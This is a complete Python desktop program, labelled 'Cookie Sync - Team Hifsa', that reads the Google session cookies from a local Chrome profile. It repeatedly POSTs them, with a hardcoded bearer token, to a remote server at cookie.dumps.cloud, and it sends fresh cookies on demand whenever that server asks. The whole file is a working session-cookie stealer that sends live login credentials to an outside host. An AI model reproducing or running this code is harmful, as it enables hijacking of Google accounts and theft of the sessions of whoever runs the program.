import json, time, threading, requests
import tkinter as tk
from tkinter import ttk, messagebox
try:
    import browser_cookie3
except ImportError:
    browser_cookie3 = None

class App:
    def __init__(self, root):
        self.root = root
        root.title("Cookie Sync - Team Hifsa")
        root.geometry("520x420")
        self.server = tk.StringVar(value="https://cookie.dumps.cloud/index.php")
        self.account = tk.StringVar(value="main")
        self.profile = tk.StringVar(value="Default")
        self.token = tk.StringVar(value="14b50bc18c2b2da6447fb22ead16ac2a")
        self.interval = tk.IntVar(value=120)
        self.running = False
        ttk.Label(root, text="Account name (kis account ko sync karna hai)").pack(anchor="w", padx=12, pady=(10,2))
        ttk.Entry(root, textvariable=self.account, width=64).pack(padx=12)
        ttk.Label(root, text="Chrome profile (Default, Profile 1, Profile 2)").pack(anchor="w", padx=12, pady=(10,2))
        self.profile_box = ttk.Combobox(root, textvariable=self.profile, width=61, values=self.list_profiles(), state="readonly")
        self.profile_box.pack(padx=12)
        ttk.Label(root, text="Interval seconds").pack(anchor="w", padx=12, pady=(10,2))
        ttk.Entry(root, textvariable=self.interval, width=16).pack(anchor="w", padx=12)
        self.btn = ttk.Button(root, text="Start Sync", command=self.toggle)
        self.btn.pack(pady=16)
        self.log = tk.Text(root, height=12, width=64)
        self.log.pack(padx=12, pady=6)
    def list_profiles(self):
        import os, json
        base = os.path.join(os.environ.get("LOCALAPPDATA",""), "Google", "Chrome", "User Data")
        profiles = []
        try:
            with open(os.path.join(base, "Local State"), encoding="utf-8") as f:
                info = json.load(f).get("profile", {}).get("info_cache", {})
            for folder, data in info.items():
                name = data.get("name", folder)
                profiles.append(folder + " - " + name)
        except Exception:
            pass
        return profiles or ["Default"]
    def write(self, msg):
        self.log.insert("end", time.strftime("%H:%M:%S ") + msg + "\n")
        self.log.see("end")
    def toggle(self):
        self.running = not self.running
        self.btn.config(text="Stop Sync" if self.running else "Start Sync")
        if self.running:
            threading.Thread(target=self.loop, daemon=True).start()
            threading.Thread(target=self.poll, daemon=True).start()
    def cookies(self):
        if not browser_cookie3:
            raise RuntimeError("browser_cookie3 not installed. Run: pip install browser-cookie3 requests")
        import os
        prof = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", self.profile.get().split(" - ")[0], "Network", "Cookies")
        cj = browser_cookie3.chrome(cookie_file=prof, domain_name="google.com")
        return [{"name": c.name, "value": c.value, "domain": c.domain, "path": c.path, "expires": c.expires, "secure": c.secure} for c in cj]
    def send(self):
        data = {"account": self.account.get(), "cookies": self.cookies(), "sent_at": int(time.time())}
        r = requests.post(self.server.get(), json=data, headers={"Authorization": "Bearer " + self.token.get()}, timeout=20)
        self.write(f"Sent {len(data['cookies'])} cookies, server {r.status_code}")
    def loop(self):
        try:
            import pythoncom; pythoncom.CoInitialize()
        except Exception:
            pass
        while self.running:
            try:
                self.send()
            except Exception as e:
                self.write("Error: " + str(e))
            time.sleep(max(30, self.interval.get()))
    def poll(self):
        try:
            import pythoncom; pythoncom.CoInitialize()
        except Exception:
            pass
        # Server can request fresh cookie immediately: GET /api/cookies/request returns {"refresh": true}
        url = self.server.get().rstrip("/") + "/request"
        while self.running:
            try:
                r = requests.get(url, headers={"Authorization": "Bearer " + self.token.get()}, timeout=20)
                if r.ok and r.json().get("refresh"):
                    self.write("Server requested fresh cookie")
                    self.send()
            except Exception:
                pass
            time.sleep(15)

if __name__ == "__main__":
    root = tk.Tk()
    App(root)
    root.mainloop()
